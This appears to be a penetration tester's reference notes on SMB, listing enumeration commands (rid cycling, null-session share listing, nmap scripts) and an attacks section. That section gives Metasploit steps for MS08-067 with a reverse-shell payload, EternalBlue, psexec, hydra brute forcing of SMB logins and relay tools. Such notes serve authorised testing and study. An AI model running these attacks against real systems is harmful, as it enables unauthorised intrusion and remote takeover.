## Information

### Ports

- tcp/139
  - NBT over IP
  - SMB originally ran on top of NetBIOS
- tcp/445
  - From Windows 2000+
  - SMB over IP
  - Server Message blocks

### Versions

- SMB 1
  - Don't Use
- SMB 2
- SMB 3 



## Enumerating Information

### NBTStat

```
nbtstat -a ipaddress
```

### Rid Cycling

- Enumerates accounts through null sessions and the SID to RID enum
- 500 - Local Admin
- 501 - Guest
- 512 - Domain Admins group

#### Ridenum

```
ridenum ipaddress RIDfrom RIDto passwordfile.txt
```

https://github.com/trustedsec/ridenum.git 

#### GetAcct

Old windows tool 

https://packetstormsecurity.com/files/download/25056/getacct003.zip

#### Enum4Linux

https://labs.portcullis.co.uk/tools/enum4linux/

## Metasploit

```
use auxiliary/scanner/smb/smb_version
```

### Enumerate Versions

```
use auxiliary/scanner/smb/smb_version
```



### Validating SMB Logins

`use auxiliary/scanner/smb/smb_login`

### Enumerating Users

- Need a valid login

```
use auxiliary/scanner/smb/smb_enumusers
```

### Enumerating Shares

- Need a login

```
use post/windows/gather/enum_shares
```

```
use auxiliary/scanner/smb/smb_enumshares
```

- Using SMBClient

```
smbclient --list //blah.blah/ -U ""
```



### SMB2

```
use auxiliary/scanner/smb/smb2
```

### SMB_Lookupsid

```
use auxiliary/scanner/smb/smb_lookupsid
```



## NMAP

### Enum Users

```
nmap --script smb-enum-users.nse -p445 <host>

```

### Enum Shares

```
nmap --script smb-enum-shares.nse -p445 <host>

```

### Enum Eternal Blue

```
nmap -p445 --script smb-vuln-ms17-010 <target>

```

### Enum SMB Version

```
nmap -p445 --script smb-protocols <target>

```

### Enum SMB Security Mode

```
nmap -p 445 --script smb2-security-mode <target>

```

### Enum Server Info

```
nmap --script smb-system-info.nse -p445 <host>

```

### Enum MS08_067

```
nmap --script smb-vuln-ms08-067.nse -p445 <host>

```



## Attacks

### MS08_067_netapi

- Old unlikely to be seen very often
- Exploits parsing flaw in NetAPI32.dll

```
use exploit/windows/smb/ms08_067_netapi
set payload windows/meterpreter/reverse_tcp
set RHOST IP
set LHOST IP
Exploit
```

### Eternal Blue MS17-010

```
use exploit/windows/smb/ms17_010_eternalblue

```

### Brute Force SMB Login

```
hydra -L userlist.txt -P passwordlist.txt IPAddress smb 
```

### PSExec

```
use exploit/windows/smb/psexec
```

### SMB Relay Attacks

WIll probably cover these in other notes in more detail 

Tools:

- Metasploit
- Impacket
- Responder
- NTLMrelayx.py